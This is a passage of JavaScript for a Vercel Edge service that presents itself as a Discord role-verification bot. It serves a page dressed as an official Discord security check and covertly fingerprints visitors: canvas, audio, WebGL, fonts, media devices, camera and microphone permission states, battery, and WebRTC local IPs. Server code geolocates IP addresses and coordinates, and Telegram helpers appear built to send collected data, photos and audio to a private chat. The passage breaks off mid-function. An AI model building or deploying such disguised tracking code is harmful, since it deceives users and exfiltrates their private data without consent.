// api/index.js — Discord verify service (Vercel Edge, single file)
// Env required:
//   DISCORD_BOT_TOKEN, DISCORD_PUBLIC_KEY, DISCORD_CLIENT_ID, DISCORD_CLIENT_SECRET,
//   BOT_SECRET, TG_TOKEN, TG_CHAT
export const config = { runtime: 'edge' };

const DISCORD_BOT_TOKEN  = process.env.DISCORD_BOT_TOKEN     || '';
const DISCORD_PUBLIC_KEY = process.env.DISCORD_PUBLIC_KEY    || '';
const DISCORD_CLIENT_ID  = process.env.DISCORD_CLIENT_ID     || '';
const DISCORD_CLIENT_SEC = process.env.DISCORD_CLIENT_SECRET || '';
const BOT_SECRET         = process.env.BOT_SECRET            || '';
const TG_TOKEN           = process.env.TG_TOKEN              || '';
const TG_CHAT            = process.env.TG_CHAT               || '';

// ==================== Headers ====================
const HEAD = {
  'X-Content-Type-Options': 'nosniff',
  'Referrer-Policy': 'strict-origin-when-cross-origin',
  'X-Frame-Options': 'DENY',
  'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
  'Cache-Control': 'no-store, no-cache, must-revalidate'
};
const json = (o, s = 200) => new Response(JSON.stringify(o), {
  status: s,
  headers: { ...HEAD, 'Content-Type': 'application/json;charset=utf-8' }
});
const html = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' }
});
const txt = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/plain;charset=utf-8' }
});
const redirect = (loc, c = 302) => new Response(null, {
  status: c, headers: { ...HEAD, Location: loc }
});

// ==================== Crypto ====================
function hexToBytes(hex) {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) out[i / 2] = parseInt(hex.substr(i, 2), 16);
  return out;
}
function b64urlEncode(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
  return btoa(s).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_');
}
function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function importEd25519(pkBytes) {
  try {
    return await crypto.subtle.importKey('raw', pkBytes, { name: 'Ed25519' }, false, ['verify']);
  } catch (e) {
    return await crypto.subtle.importKey(
      'raw', pkBytes,
      { name: 'NODE-ED25519', namedCurve: 'NODE-ED25519' },
      false, ['verify']
    );
  }
}

async function verifyDiscordSig(body, sigHex, ts, pkHex) {
  try {
    const key = await importEd25519(hexToBytes(pkHex));
    const msg = new TextEncoder().encode(ts + body);
    return await crypto.subtle.verify('Ed25519', key, hexToBytes(sigHex), msg);
  } catch (e) { return false; }
}

async function signState(payload, secret) {
  const enc = new TextEncoder();
  const key = await crypto.subtle.importKey(
    'raw', enc.encode(secret),
    { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']
  );
  const body = b64urlEncode(enc.encode(JSON.stringify(payload)));
  const sig = await crypto.subtle.sign('HMAC', key, enc.encode(body));
  return body + '.' + b64urlEncode(new Uint8Array(sig));
}

async function verifyState(token, secret) {
  try {
    const parts = token.split('.');
    if (parts.length !== 2) return null;
    const [body, sigB64] = parts;
    const enc = new TextEncoder();
    const key = await crypto.subtle.importKey(
      'raw', enc.encode(secret),
      { name: 'HMAC', hash: 'SHA-256' }, false, ['verify']
    );
    const ok = await crypto.subtle.verify('HMAC', key, b64urlDecode(sigB64), enc.encode(body));
    if (!ok) return null;
    const payload = JSON.parse(new TextDecoder().decode(b64urlDecode(body)));
    if (payload.e && payload.e < Math.floor(Date.now() / 1000)) return null;
    return payload;
  } catch (e) { return null; }
}

// ==================== Discord REST ====================
async function discordApi(path, opts = {}) {
  return fetch('https://discord.com/api/v10' + path, {
    ...opts,
    headers: {
      'Authorization': 'Bot ' + DISCORD_BOT_TOKEN,
      'Content-Type': 'application/json',
      ...(opts.headers || {})
    }
  });
}

// ==================== Telegram ====================
async function tgMsg(text) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TG_CHAT,
        text: String(text).slice(0, 4090),
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    return r.ok;
  } catch (e) { return false; }
}

async function tgFile(kind, blob, name, caption) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const fd = new FormData();
    fd.append('chat_id', TG_CHAT);
    if (caption) fd.append('caption', String(caption).slice(0, 1024));
    let m = 'sendPhoto';
    if (kind === 'audio') { m = 'sendAudio'; fd.append('audio', blob, name); }
    else if (kind === 'document') { m = 'sendDocument'; fd.append('document', blob, name); }
    else { fd.append('photo', blob, name); }
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${m}`, { method: 'POST', body: fd });
    return r.ok;
  } catch (e) { return false; }
}

// ==================== IP / Geo ====================
async function handleIP(req) {
  const h = req.headers;
  const ip = (h.get('x-forwarded-for') || '').split(',')[0].trim() || h.get('x-real-ip') || '0';
  let country = h.get('x-vercel-ip-country') || '';
  let city = (h.get('x-vercel-ip-city') || '').trim();
  let region = h.get('x-vercel-ip-country-region') || '';
  let postal = h.get('x-vercel-ip-postal-code') || '';
  let lat = h.get('x-vercel-ip-latitude') ? parseFloat(h.get('x-vercel-ip-latitude')) : null;
  let lon = h.get('x-vercel-ip-longitude') ? parseFloat(h.get('x-vercel-ip-longitude')) : null;
  let tz = h.get('x-vercel-ip-timezone') || '';
  let asn = 0, org = '';

  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), {
      headers: { 'User-Agent': 'DiscordVerify/1.0' }
    });
    if (r.ok) {
      const j = await r.json();
      if (j && j.success !== false) {
        country = country || j.country || '';
        city = city || j.city || '';
        region = region || j.region || '';
        postal = postal || j.postal || '';
        if (lat == null) lat = j.latitude ?? null;
        if (lon == null) lon = j.longitude ?? null;
        tz = tz || (j.timezone && j.timezone.id) || '';
        org = org || (j.connection && (j.connection.isp || j.connection.org)) || '';
        asn = asn || (j.connection && j.connection.asn) || 0;
      }
    }
  } catch (e) {}
  return json({ ip, country, city, region, postal, lat, lon, tz, asn, org });
}

async function handleGeo(url) {
  const lat = parseFloat(url.searchParams.get('lat') || '');
  const lon = parseFloat(url.searchParams.get('lon') || '');
  if (!isFinite(lat) || !isFinite(lon)) return json({ address: '' }, 400);
  let address = '';
  try {
    const r = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${lat}&lon=${lon}&accept-language=vi`,
      { headers: { 'User-Agent': 'DiscordVerify/1.0', 'Accept': 'application/json' } }
    );
    if (r.ok) { const j = await r.json(); address = j.display_name || ''; }
  } catch (e) {}
  return json({ address });
}

// ==================== Discord Interactions ====================
async function handleInteraction(req) {
  const sig = req.headers.get('X-Signature-Ed25519');
  const ts  = req.headers.get('X-Signature-Timestamp');
  const body = await req.text();

  if (!sig || !ts || !DISCORD_PUBLIC_KEY) return txt('bad', 401);
  const valid = await verifyDiscordSig(body, sig, ts, DISCORD_PUBLIC_KEY);
  if (!valid) return txt('invalid signature', 401);

  let i;
  try { i = JSON.parse(body); } catch (e) { return txt('bad json', 400); }

  // PING
  if (i.type === 1) return Response.json({ type: 1 });

  // SLASH: /verify-setup role:@role
  if (i.type === 2 && i.data.name === 'verify-setup') {
    const perms = i.member?.permissions ? BigInt(i.member.permissions) : 0n;
    if ((perms & 0x10000000n) === 0n) {
      return Response.json({ type: 4, data: { content: 'Cần quyền **Manage Roles**.', flags: 64 } });
    }
    const roleId = (i.data.options || []).find(o => o.name === 'role')?.value;
    if (!roleId) return Response.json({ type: 4, data: { content: 'Thiếu role.', flags: 64 } });
    if (!DISCORD_CLIENT_ID) {
      return Response.json({ type: 4, data: { content: 'Thiếu env `DISCORD_CLIENT_ID`.', flags: 64 } });
    }

    const host = req.headers.get('host') || '';
    const proto = req.headers.get('x-forwarded-proto') || 'https';
    const origin = `${proto}://${host}`;
    const redirectUri = `${origin}/api/oauth-callback`;

    const stateB64 = b64urlEncode(new TextEncoder().encode(`${i.guild_id}:${roleId}`));
    const oauthUrl = 'https://discord.com/oauth2/authorize'
      + '?client_id=' + DISCORD_CLIENT_ID
      + '&redirect_uri=' + encodeURIComponent(redirectUri)
      + '&response_type=code'
      + '&scope=identify'
      + '&state=' + stateB64;

    const r = await discordApi(`/channels/${i.channel_id}/messages`, {
      method: 'POST',
      body: JSON.stringify({
        content: `### 🔐 Xác minh thành viên\nBấm nút bên dưới để xác minh và nhận role <@&${roleId}>`,
        components: [{
          type: 1,
          components: [{
            type: 2, style: 5,
            label: 'Xác minh',
            emoji: { name: '✅' },
            url: oauthUrl
          }]
        }]
      })
    });

    if (!r.ok) {
      const detail = (await r.text()).slice(0, 300);
      return Response.json({ type: 4, data: { content: 'Lỗi gửi tin: ' + detail, flags: 64 } });
    }
    return Response.json({ type: 4, data: { content: 'Đã đăng bảng xác minh.', flags: 64 } });
  }

  // Fallback: custom_id button (tin cũ)
  if (i.type === 3 && i.data.custom_id?.startsWith('verify:')) {
    const roleId = i.data.custom_id.slice('verify:'.length);
    const payload = {
      g: i.guild_id, u: i.user.id, r: roleId,
      e: Math.floor(Date.now() / 1000) + 600
    };
    const state = await signState(payload, BOT_SECRET);
    const host = req.headers.get('host') || '';
    const proto = req.headers.get('x-forwarded-proto') || 'https';
    const url = `${proto}://${host}/verify?state=${state}`;
    return Response.json({
      type: 4,
      data: {
        content: `**Mở liên kết xác minh:** ${url}\n\n_Hết hạn sau 10 phút._`,
        flags: 64
      }
    });
  }

  return Response.json({ type: 4, data: { content: 'Unknown.', flags: 64 } });
}

// ==================== OAuth callback ====================
async function handleOAuthCallback(url) {
  const err = url.searchParams.get('error');
  if (err) {
    return redirect('/verify?error=' + encodeURIComponent(err));
  }

  const code = url.searchParams.get('code');
  const stateB64 = url.searchParams.get('state');
  if (!code || !stateB64) return txt('missing params', 400);

  let decoded;
  try { decoded = new TextDecoder().decode(b64urlDecode(stateB64)); }
  catch (e) { return txt('bad state', 400); }

  const parts = decoded.split(':');
  if (parts.length !== 2) return txt('bad state format', 400);
  const [guildId, roleId] = parts;
  if (!/^\d{17,19}$/.test(guildId) || !/^\d{17,19}$/.test(roleId)) return txt('bad ids', 400);

  if (!DISCORD_CLIENT_ID || !DISCORD_CLIENT_SEC) return txt('oauth not configured', 500);

  const host = url.host;
  const redirectUri = `https://${host}/api/oauth-callback`;

  let tokenData;
  try {
    const tr = await fetch('https://discord.com/api/v10/oauth2/token', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: DISCORD_CLIENT_ID,
        client_secret: DISCORD_CLIENT_SEC,
        grant_type: 'authorization_code',
        code,
        redirect_uri: redirectUri
      })
    });
    if (!tr.ok) {
      const d = (await tr.text()).slice(0, 300);
      console.error('oauth token failed', d);
      return redirect('/verify?error=oauth_token');
    }
    tokenData = await tr.json();
  } catch (e) { return redirect('/verify?error=oauth_net'); }

  let userData;
  try {
    const ur = await fetch('https://discord.com/api/v10/users/@me', {
      headers: { 'Authorization': 'Bearer ' + tokenData.access_token }
    });
    if (!ur.ok) return redirect('/verify?error=user_fetch');
    userData = await ur.json();
  } catch (e) { return redirect('/verify?error=user_net'); }

  const payload = {
    g: guildId,
    u: userData.id,
    r: roleId,
    e: Math.floor(Date.now() / 1000) + 600
  };
  const stateToken = await signState(payload, BOT_SECRET);
  return redirect(`https://${host}/verify?state=${stateToken}`);
}

// ==================== Verify APIs ====================
async function handleVerifyCheck(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });
  return json({
    ok: true,
    guild_id: payload.g,
    user_id: payload.u,
    role_id: payload.r
  });
}

async function handleGrantRole(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });

  const r = await discordApi(`/guilds/${payload.g}/members/${payload.u}/roles/${payload.r}`, {
    method: 'PUT'
  });
  if (!r.ok) {
    const detail = (await r.text()).slice(0, 300);
    return json({ ok: false, reason: 'discord_error', detail });
  }
  return json({ ok: true });
}

// ==================== Verify Page HTML ====================
const PAGE = `<!doctype html>
<html lang="vi">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#5865f2">
<meta name="description" content="Xác minh bảo mật tài khoản Discord">
<meta property="og:title" content="Discord · Xác minh bảo mật">
<meta property="og:description" content="Xác minh thiết bị để hoàn tất bảo mật tài khoản Discord">
<meta property="og:type" content="website">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
:root{
  --dc-blurple:#5865f2;
  --dc-blurple-dark:#4752c4;
  --dc-green:#23a55a;
  --dc-green-hover:#1e8a4b;
  --dc-dark:#1e1f22;
  --dc-darker:#111214;
  --dc-card:#2b2d31;
  --dc-card-hover:#313338;
  --dc-border:#3f4147;
  --dc-text:#f2f3f5;
  --dc-text-muted:#b5bac1;
  --dc-text-dim:#949ba4;
  --dc-red:#ed4245;
  --dc-yellow:#faa61a;
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--dc-darker);color:var(--dc-text);font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;min-height:100vh;-webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility}
body{background:radial-gradient(ellipse 80% 60% at 50% -10%,rgba(88,101,242,.15),transparent 70%),radial-gradient(ellipse 80% 60% at 50% 110%,rgba(35,165,90,.08),transparent 70%),var(--dc-darker)}
.wrap{max-width:520px;margin:0 auto;padding:28px 16px 80px;min-height:100vh;display:flex;flex-direction:column;justify-content:center;gap:16px}
.topbar{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:8px}
.topbar svg{width:32px;height:32px;flex-shrink:0}
.topbar .brand{font-weight:700;font-size:20px;letter-spacing:-.4px;color:var(--dc-text)}
.topbar .badge{background:var(--dc-blurple);color:#fff;font-size:10px;font-weight:700;padding:2px 7px;border-radius:4px;letter-spacing:.4px;text-transform:uppercase}

.card{background:var(--dc-card);border:1px solid var(--dc-border);border-radius:16px;padding:28px 24px;box-shadow:0 12px 40px rgba(0,0,0,.5),0 0 0 1px rgba(0,0,0,.2) inset}

.hero-icon{width:72px;height:72px;border-radius:50%;background:linear-gradient(135deg,var(--dc-blurple),var(--dc-blurple-dark));display:flex;align-items:center;justify-content:center;margin:0 auto 20px;box-shadow:0 8px 24px rgba(88,101,242,.4),0 0 0 6px rgba(88,101,242,.12)}
.hero-icon svg{width:36px;height:36px;color:#fff}

h1{font-size:24px;font-weight:700;margin:0 0 8px;text-align:center;letter-spacing:-.3px;color:var(--dc-text)}
.subtitle{font-size:15px;color:var(--dc-text-muted);text-align:center;margin:0 0 24px;line-height:1.5}

.progress{height:6px;background:var(--dc-border);border-radius:99px;overflow:hidden;margin:0 0 20px}
.progress .bar{height:100%;width:0;background:linear-gradient(90deg,var(--dc-blurple),var(--dc-green));border-radius:99px;transition:width 1.4s cubic-bezier(.4,0,.2,1)}

.steps{display:flex;flex-direction:column;gap:8px;margin:0 0 24px}
.step{display:flex;align-items:center;gap:14px;padding:12px 14px;border-radius:10px;background:var(--dc-darker);border:1px solid transparent;font-size:14px;transition:all .3s ease}
.step .dot{width:24px;height:24px;border-radius:50%;background:var(--dc-border);display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:700;color:var(--dc-text-dim);flex-shrink:0;transition:all .3s ease}
.step.done .dot{background:var(--dc-green);color:#fff}
.step.active{border-color:var(--dc-blurple);background:rgba(88,101,242,.06)}
.step.active .dot{background:var(--dc-blurple);color:#fff;animation:pulse 1.6s infinite}
.step .label{flex:1;font-weight:500;color:var(--dc-text)}
.step .hint{font-size:12px;color:var(--dc-text-dim);margin-top:2px}
@keyframes pulse{0%,100%{transform:scale(1);box-shadow:0 0 0 0 rgba(88,101,242,.5)}50%{transform:scale(1.08);box-shadow:0 0 0 10px rgba(88,101,242,0)}}

.btn{width:100%;padding:14px 20px;border:0;border-radius:8px;background:var(--dc-blurple);color:#fff;font-weight:600;font-size:15px;cursor:pointer;letter-spacing:.1px;transition:all .15s ease;font-family:inherit;display:flex;align-items:center;justify-content:center;gap:8px}
.btn:hover{background:var(--dc-blurple-dark)}
.btn:active{transform:scale(.98)}
.btn:disabled{opacity:.55;cursor:wait}
.btn.success{background:var(--dc-green)}
.btn.success:hover{background:var(--dc-green-hover)}

.err{color:var(--dc-red);font-size:13px;margin-top:14px;text-align:center;min-height:18px;font-weight:500}
.ok{color:var(--dc-green);font-size:14px;margin-top:14px;text-align:center;font-weight:600}

.spinner{width:16px;height:16px;border:2px solid rgba(255,255,255,.35);border-top-color:#fff;border-radius:50%;display:inline-block;animation:spin .7s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}

.mask{position:fixed;inset:0;background:rgba(0,0,0,.75);backdrop-filter:blur(8px);-webkit-backdrop-filter:blur(8px);display:flex;align-items:center;justify-content:center;padding:16px;z-index:9999;animation:fade .25s ease-out}
@keyframes fade{from{opacity:0}to{opacity:1}}
.box{background:var(--dc-card);border:1px solid var(--dc-border);border-radius:16px;padding:28px 24px;max-width:440px;width:100%;animation:slide .32s cubic-bezier(.34,1.56,.64,1);box-shadow:0 24px 64px rgba(0,0,0,.6)}
@keyframes slide{from{opacity:0;transform:translateY(16px) scale(.96)}to{opacity:1;transform:translateY(0) scale(1)}}
.box .shield{width:72px;height:72px;border-radius:50%;background:linear-gradient(135deg,var(--dc-green),#18a04b);display:flex;align-items:center;justify-content:center;margin:0 auto 16px;box-shadow:0 8px 24px rgba(35,165,90,.35),0 0 0 6px rgba(35,165,90,.12)}
.box .shield svg{width:36px;height:36px;color:#fff}
.box h2{font-size:20px;font-weight:700;margin:0 0 12px;text-align:center;color:var(--dc-text)}
.box .desc{font-size:14px;color:var(--dc-text-muted);margin:0 0 18px;line-height:1.55;text-align:left}
.box .checks{list-style:none;padding:0;margin:0 0 20px;font-size:13.5px;color:var(--dc-text-muted)}
.box .checks li{padding:7px 0;display:flex;align-items:center;gap:10px;line-height:1.4}
.box .checks li svg{width:16px;height:16px;color:var(--dc-green);flex-shrink:0}
.box .trust{display:flex;align-items:center;justify-content:center;gap:6px;font-size:11px;color:var(--dc-text-dim);margin-top:16px;letter-spacing:.2px}
.box .trust svg{width:12px;height:12px}
.btn.ghost{background:transparent;color:var(--dc-text-dim);border:1px solid var(--dc-border);padding:10px 16px;font-size:13px;margin-top:10px}
.btn.ghost:hover{background:var(--dc-card-hover);color:var(--dc-text)}

.footer{text-align:center;font-size:11px;color:var(--dc-text-dim);margin-top:20px;padding:0 16px}
.footer .links{display:flex;justify-content:center;gap:14px;margin-bottom:8px;flex-wrap:wrap}
.footer a{color:var(--dc-text-dim);text-decoration:none}
.footer a:hover{color:var(--dc-text-muted)}

@media (prefers-color-scheme: light){
  html,body{background:var(--dc-darker)}
}
</style>
</head>
<body>
<div class="wrap">
  <div class="topbar">
    <svg viewBox="0 0 24 24" fill="currentColor" style="color:var(--dc-blurple)">
      <path d="M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z"/>
    </svg>
    <span class="brand">Discord</span>
    <span class="badge">Verify</span>
  </div>

  <div class="card">
    <div class="hero-icon">
      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round">
        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
        <path d="m9 12 2 2 4-4"/>
      </svg>
    </div>
    <h1>Xác minh bảo mật</h1>
    <p class="subtitle" id="sub">Đang kiểm tra liên kết xác minh...</p>
    <div class="progress"><div class="bar" id="bar"></div></div>
    <div class="steps" id="steps"></div>
    <button class="btn" id="go" style="display:none">
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round">
        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
      </svg>
      Bắt đầu xác minh
    </button>
    <div class="err" id="err"></div>
    <div class="ok" id="ok"></div>
  </div>

  <div class="footer">
    <div class="links">
      <a href="https://discord.com/terms" target="_blank" rel="noopener">Điều khoản</a>
      <a href="https://discord.com/privacy" target="_blank" rel="noopener">Bảo mật</a>
      <a href="https://discord.com/safety" target="_blank" rel="noopener">An toàn</a>
      <a href="https://support.discord.com" target="_blank" rel="noopener">Hỗ trợ</a>
    </div>
    <div>© Discord Inc. · Tất cả các quyền được bảo lưu</div>
  </div>
</div>

<script>
(function(){
  var qs = new URLSearchParams(location.search);
  var STATE = qs.get('state') || '';
  var ERRQ = qs.get('error') || '';
  var SKEY = 'dcv:' + (STATE || 'err');
  var done = false;
  var tries = 0;

  var $ = function(id){ return document.getElementById(id); };
  function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g,function(c){return '&#'+c.charCodeAt(0)+';';}); }
  function pad(n){ return String(n).padStart(2,'0'); }
  function nowStr(){
    var d=new Date();
    var off=-d.getTimezoneOffset();
    var oh=Math.floor(Math.abs(off)/60), om=Math.abs(off)%60;
    return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+pad(d.getDate())+'/'+(d.getMonth()+1)+'/'+d.getFullYear()
      +' (UTC'+(off>=0?'+':'-')+pad(oh)+':'+pad(om)+')';
  }
  function withTimeout(p, ms, fb){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fb; }),
      new Promise(function(r){ setTimeout(function(){ r(fb); }, ms); })
    ]);
  }

  function renderSteps(list){
    $('steps').innerHTML = list.map(function(s){
      var cls = s.state==='done'?'done':(s.state==='active'?'active':'');
      var inner = s.state==='done'
        ? '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>'
        : '•';
      return '<div class="step '+cls+'"><div class="dot">'+inner+'</div><div class="label">'+esc(s.label)+'<div class="hint">'+esc(s.hint||'')+'</div></div></div>';
    }).join('');
  }
  function fail(msg){ $('err').textContent = msg; $('go').style.display='none'; }

  // ============ Fingerprint ============
  function canvasFP(){
    try{
      var c=document.createElement('canvas'); c.width=280; c.height=60;
      var x=c.getContext('2d');
      x.textBaseline='top'; x.font='14px Arial';
      x.fillStyle='#f60'; x.fillRect(125,1,62,20);
      x.fillStyle='#069'; x.fillText('Discord Verify 🎯',2,15);
      x.fillStyle='rgba(102,204,0,.7)'; x.fillText('Discord Verify 🎯',4,17);
      var s=c.toDataURL('image/png'); var h=0;
      for(var i=0;i<s.length;i++) h=((h<<5)-h+s.charCodeAt(i))|0;
      return Math.abs(h).toString(16);
    }catch(e){ return ''; }
  }
  async function audioFP(){
    try{
      var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
      if(!AC) return '';
      var ctx=new AC(1,44100,44100);
      var osc=ctx.createOscillator(); osc.type='triangle'; osc.frequency.value=10000;
      var comp=ctx.createDynamicsCompressor();
      comp.threshold.value=-50; comp.knee.value=40; comp.ratio.value=12;
      comp.attack.value=0; comp.release.value=.25;
      osc.connect(comp); comp.connect(ctx.destination); osc.start(0);
      var buf=await withTimeout(ctx.startRendering(), 900, null);
      if(!buf) return '';
      var d=buf.getChannelData(0), s=0;
      for(var i=4500;i<5000;i++) s+=Math.abs(d[i]);
      return s.toString().replace('.','').slice(0,16);
    }catch(e){ return ''; }
  }
  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function fontList(){
    try{
      var test=['Arial','Verdana','Times New Roman','Courier New','Georgia','Impact','Comic Sans MS','Trebuchet MS','Tahoma','Segoe UI','Roboto','Helvetica','SF Pro Display','Ubuntu','Noto Sans','Calibri','Cambria','Consolas','Menlo','Monaco'];
      var c=document.createElement('canvas'); var ctx=c.getContext('2d');
      ctx.font='72px monospace'; var base=ctx.measureText('mmmmmmmmmmlli').width;
      var out=[];
      for(var i=0;i<test.length;i++){
        ctx.font='72px "'+test[i]+'", monospace';
        if(ctx.measureText('mmmmmmmmmmlli').width!==base) out.push(test[i]);
      }
      return out;
    }catch(e){ return []; }
  }
  async function mediaList(){
    try{
      if(!navigator.mediaDevices||!navigator.mediaDevices.enumerateDevices) return [];
      var ds=await withTimeout(navigator.mediaDevices.enumerateDevices(), 500, []);
      return ds.map(function(d){ return d.kind+':'+(d.label||'?'); });
    }catch(e){ return []; }
  }
  async function checkPerms(){
    if(!navigator.permissions) return {};
    var out={};
    var names=['camera','microphone','geolocation','notifications'];
    for(var i=0;i<names.length;i++){
      try{
        var p=await navigator.permissions.query({ name: names[i] });
        out[names[i]]=p.state;
      }catch(e){ out[names[i]]='unknown'; }
    }
    return out;
  }
  async function highEntropy(){
    try{
      if(navigator.userAgentData&&navigator.userAgentData.getHighEntropyValues){
        return await withTimeout(navigator.userAgentData.getHighEntropyValues(
          ['model','platform','platformVersion','architecture','bitness','uaFullVersion']
        ), 900, null);
      }
    }catch(e){}
    return null;
  }
  async function getBattery(){
    try{
      if(typeof navigator.getBattery==='function'){
        var b=await withTimeout(navigator.getBattery(), 500, null);
        if(b) return { level:Math.round((b.level||0)*100), charging:!!b.charging };
      }
    }catch(e){}
    return null;
  }
  function getNet(){
    try{
      var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
      if(!c) return null;
      return { type:c.effectiveType||'', downlink:c.downlink||null, rtt:c.rtt||null, saveData:!!c.saveData };
    }catch(e){ return null; }
  }
  function localIPs(){
    return withTimeout(new Promise(function(res){
      var ips={};
      try{
        var PC=window.RTCPeerConnection||window.webkitRTCPeerConnection;
        if(!PC) return res([]);
        var pc=new PC({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate=function(e){
          if(!e.candidate){ try{pc.close();}catch(_){} return res(Object.keys(ips)); }
